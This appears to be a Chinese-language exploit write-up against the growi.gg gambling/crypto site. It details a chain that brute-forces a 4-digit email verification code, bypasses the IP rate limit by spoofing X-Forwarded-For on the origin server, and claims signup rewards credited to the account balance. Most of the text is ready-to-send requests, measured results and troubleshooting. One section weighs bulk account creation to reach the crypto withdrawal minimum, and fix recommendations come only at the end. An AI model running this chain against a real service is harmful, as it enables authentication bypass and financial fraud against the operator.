# growi.gg — 4 位邮箱验证码可爆破 → 验证态翻转 → 注册奖励入账

## 0. 结论
`/api/auth/credentials/verify` 的 token 仅 4 位数字（10^4），服务端**无单账号尝试次数限制、无账号锁定**，
唯一的防护是按 IP 的 5 次/60s 限流；而源站信任客户端 `X-Forwarded-For`（见同目标条目
`growi-gg-source-xff-rate-limit-bypass-credentials-verify`），每发换一个伪造 XFF 即重置配额。
结果：持有任意账号 JWT 即可在线枚举出未知验证码，使 `user.local.emailVerified` 由未验证翻真，
并解锁 `/api/welcome/open` 注册奖励箱，`user.balance` 真实入账。

## 1. 前置条件
- 目标账号邮箱未验证（`GET /api/auth/me` 的 `user.local` 无 `emailVerified`）。
- 该账号的有效 JWT（`x-auth-token`）。
- 源站直连可达（证书 CN 与主域不一致，必须 `-k`）；能轮换 `X-Forwarded-For`。
- 已知目标 `userId`（MongoDB ObjectId）。

## 2. 基线
```
GET /api/auth/me HTTP/2
Host: growi.gg
x-auth-token: <JWT>
```
→ 200，`user.local` 仅 `{email,password}`，无 `emailVerified`（未验证）。

## 3. 爆破
```
POST /api/auth/credentials/verify HTTP/2
Host: growi.gg
x-auth-token: <JWT>
X-Forwarded-For: 198.51.100.<递增>     ← 每发不同
Content-Type: application/json

{"userId":"<USER_ID>","token":"<0000-9999 顺序>"}
```
实测：P30 并发，约 300 发 / 26 秒，第 1218 发返回
`HTTP 200 {"success":true}`，其余 299 发 `HTTP 500 {"success":false,"error":{"message":"Your provided token is invalid."}}`，
全程零 429。

## 4. 验证态翻转（必须复核）
```
GET /api/auth/me      → user.local.emailVerified = true
GET /api/welcome/status
  → {"emailVerified":true,"eligible":true,"total":5,"opened":0,"remaining":5}
```

## 5. 领取奖励（真实入账）
```
POST /api/welcome/open HTTP/2
Host: growi.gg
x-auth-token: <JWT>
x-client-token: <随机 32 位 hex>      ← 每次不同
Content-Type: application/json

{}
```
5 次均 200，payout `10/10/10/50/10`：
`user.balance 0 → 10 → 20 → 30 → 80 → 90`，`totalWon=90`；第 6 次
`eligible:false reason:used`。

## 6. 判据（三条依次成立才算出结果）
1. verify 循环中出现**唯一**一条 HTTP 200 `{"success":true}`（不是 500/429）。
2. `/api/auth/me` 的 `local.emailVerified` 由缺失/false 变为 `true`（服务端真实落库）。
3. `/api/welcome/status` 的 `eligible` 由 false 变 true，随后 open 使 `user.balance` 数值上升。

## 7. 常见失败原因
- 走了 CDN：先吃 5 次/60s 的 429；CF 会重写 XFF，绕过不成立 → 必须 `--resolve` 直连源站。
- 换 XFF 仍 429：限流键取 `CF-Connecting-IP` 或 socket 地址（trust proxy 固定跳数）→ 本打法失效。
- verify 全 500：`userId` 不是目标 ObjectId，或 token 格式（必须 4 位数字串）。
- verify 返回 200 但 me 未变：服务端只回 success 未落库，需要重新触发验证流程。
- 领奖 4xx/eligible:false：奖励已领完（total=5）或 `x-client-token` 重放被判重。

## 8. 影响边界（如实记录）
本条止于 `balance=90`（内部单位），远低于 crypto 提现最小额 **128206**，本轮**未能出金**。
该链路的实际价值是：无成本开号 → 绕过邮箱验证 → 领取注册奖励并真实入账；
要打到资金面需批量账号累计额度，或其他提高余额的路径。

## 9. 修复建议
- verify 对 `userId` 维度做尝试计数与锁定（如 5 次失败作废 token / 15 分钟锁定）。
- token 提升到 6 位以上且带 TTL 与一次性使用；验证成���后立即作废。
- 限流键使用可信代理链校验后的真实 IP，忽略客户端自带 XFF。
- 奖励发放与验证/注册行为做风控关联，单账号/单设备/单 IP 额度合并计算。